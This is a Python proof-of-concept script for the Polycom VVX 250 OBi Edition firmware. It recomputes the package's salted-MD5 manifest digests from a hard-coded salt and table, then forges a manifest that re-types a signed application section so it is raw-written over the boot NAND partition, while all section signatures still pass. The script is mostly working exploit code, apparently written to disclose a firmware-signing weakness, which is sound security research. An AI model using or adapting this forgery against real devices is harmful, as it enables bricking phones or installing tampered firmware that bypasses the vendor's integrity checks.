#!/usr/bin/env python3
"""PoC (static analysis only) - forge the Skyline_FW_PKG0 manifest of the
Polycom VVX 250 OBi Edition firmware OBi_Edition-6-4-3-10072.fw.

The package manifest (0x400-byte header + 0x40-byte section entries: type /
offset / size / flash_dst) is NOT covered by the per-section signature.  It is
only protected by

    header_digest  = MD5( SALT || header[0:1024] with digest@0x28 zeroed
                          || SBOX[sel : sel+sb] )
        sel = (hdr[0x3c] >> 1) & 0x80 ,  sb = hdr[0x3c] & 0x7f
    section_digest = MD5( SALT || section[0:size] with digest@0x20 zeroed )

with a hard-coded salt string and a slice of a public constant table, both
taken from the device binary root/obi/obiapp (0x6c574 / 0x6c6cc).  Anyone who
has the firmware can therefore recompute both digests and re-type / re-order
genuinely signed sections without touching a single signed byte.

This script only READS the official package.  It never contacts a device and
never executes anything from the firmware.  Without --out it writes nothing.
"""
import argparse, hashlib, struct, sys

SALT = b"Goodbye! Reboot Now"      # obiapp .data 0x5754e8 (strlen() -> 19)
SBOX = bytes.fromhex("52096ad53036a538bf40a39e81f3d7fb7ce339829b2fff87348e4344c4dee9cb547b9432a6c2233dee4c950b42fac34e082ea16628d924b2765ba2496d8bd12572f8f66486689816d4a45ccc5d65b6926c704850fdedb9da5e154657a78d9d8490d8ab008cbcd30af7e45805b8b34506d02c1e8fca3f0f02c1afbd0301138a6b3a9111414f67dcea97f2cfcef0b4e67396ac7422e7ad3585e2f937e81c75df6e47f11a711d29c5896fb7620eaa18be1bfc563e4bc6d279209adbc0fe78cd5af41fdda8338807c731b11210592780ec5f60517fa919b54a0d2de57a9f93c99cefa0e03b4dae2af5b0c8ebbb3c83539961172b047eba77d626e169146355210c7d")   # obiapp .rodata 0x2d7e6f.. (AES S-box from index 0x48), 256 bytes

def u32(b, o):
    return struct.unpack_from("<I", b, o)[0]

def header_digest(hdr):
    h = bytearray(hdr[:0x400]); h[0x28:0x38] = b"\0" * 16
    w = u32(h, 0x3c); sb = w & 0x7f; sel = (w >> 1) & 0x80
    return hashlib.md5(SALT + bytes(h) + SBOX[sel:sel + sb]).digest()

def section_digest(sec):
    s = bytearray(sec); s[0x20:0x30] = b"\0" * 16
    return hashlib.md5(SALT + bytes(s)).digest()

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("firmware")
    ap.add_argument("--out", help="write the forged package here (optional)")
    a = ap.parse_args()
    fw = open(a.firmware, "rb").read()            # read-only
    assert fw[:15] == b"Skyline_FW_PKG0"
    n = u32(fw, 0x80)
    print("[*] package: %s (%d bytes), %d sections" % (a.firmware.split("/")[-1], len(fw), n))
    print("[*] original header digest @0x28 : %s  recomputed: %s  match=%s"
          % (fw[0x28:0x38].hex(), header_digest(fw).hex(), header_digest(fw) == fw[0x28:0x38]))
    ents = []
    for i in range(n):
        e = 0xc0 + 0x40 * i
        off, dst, size = u32(fw, e + 4), u32(fw, e + 8), u32(fw, e + 0xc)
        sec = fw[off:off + size]
        ents.append((e, off, dst, size))
        print("[*] section %d: type=%d flags=%02x%02x offset=0x%06x flash_dst=0x%08x size=0x%x"
              % (i, fw[e], fw[e + 1], fw[e + 2], off, dst, size))
        print("      preamble digest @+0x20: %s  recomputed: %s  match=%s"
              % (sec[0x20:0x30].hex(), section_digest(sec).hex(), section_digest(sec) == sec[0x20:0x30]))
        print("      body MD5 == manifest entry MD5 @+0x10: %s"
              % (hashlib.md5(sec[0x40:]).digest() == fw[e + 0x10:e + 0x20]))
    # ---- forge: re-type the signed OBi application section (type 3) as type 5 ----
    tgt = [x for x in ents if fw[x[0]] == 3][0]
    e, off, dst, size = tgt
    forged = bytearray(fw)
    forged[e] = 5                                    # type 5 = "Kernel/BootRom" -> raw MTD write
    forged[e + 8:e + 12] = struct.pack("<I", 0x00800000)   # BootROM1-nand location (partition table)
    forged[0x28:0x38] = header_digest(forged)        # re-sign the manifest (MD5 only!)
    print("[+] forged manifest: section@0x%x type 3 -> 5, flash_dst 0x%08x -> 0x00800000" % (e, dst))
    print("[+] new header digest @0x28      : %s  recomputed: %s  match=%s"
          % (forged[0x28:0x38].hex(), header_digest(forged).hex(), header_digest(forged) == forged[0x28:0x38]))
    same = all(section_digest(forged[o:o + s]) == fw[o + 0x20:o + 0x30] for _, o, _, s in ents)
    print("[+] every section digest still valid, signed bodies untouched: %s" % same)
    print("[+] bytes changed outside the 0x400-byte manifest: %d"
          % sum(1 for i in range(0x400, len(fw)) if fw[i] != forged[i]))
    print("[!] device path (obiapp 0x700bc): type 5 -> raw write of the 37,839,448-byte app image")
    print("    into BootROM1-nand (32 MiB) via 0x6ac00 -> 0x6a8c4 (erases/writes 32 MiB, then -99)")
    if a.out:
        open(a.out, "wb").write(forged)
        print("[+] wrote %s" % a.out)
    else:
        print("[*] no file written (use --out to emit the forged package)")

if __name__ == "__main__":
    main()
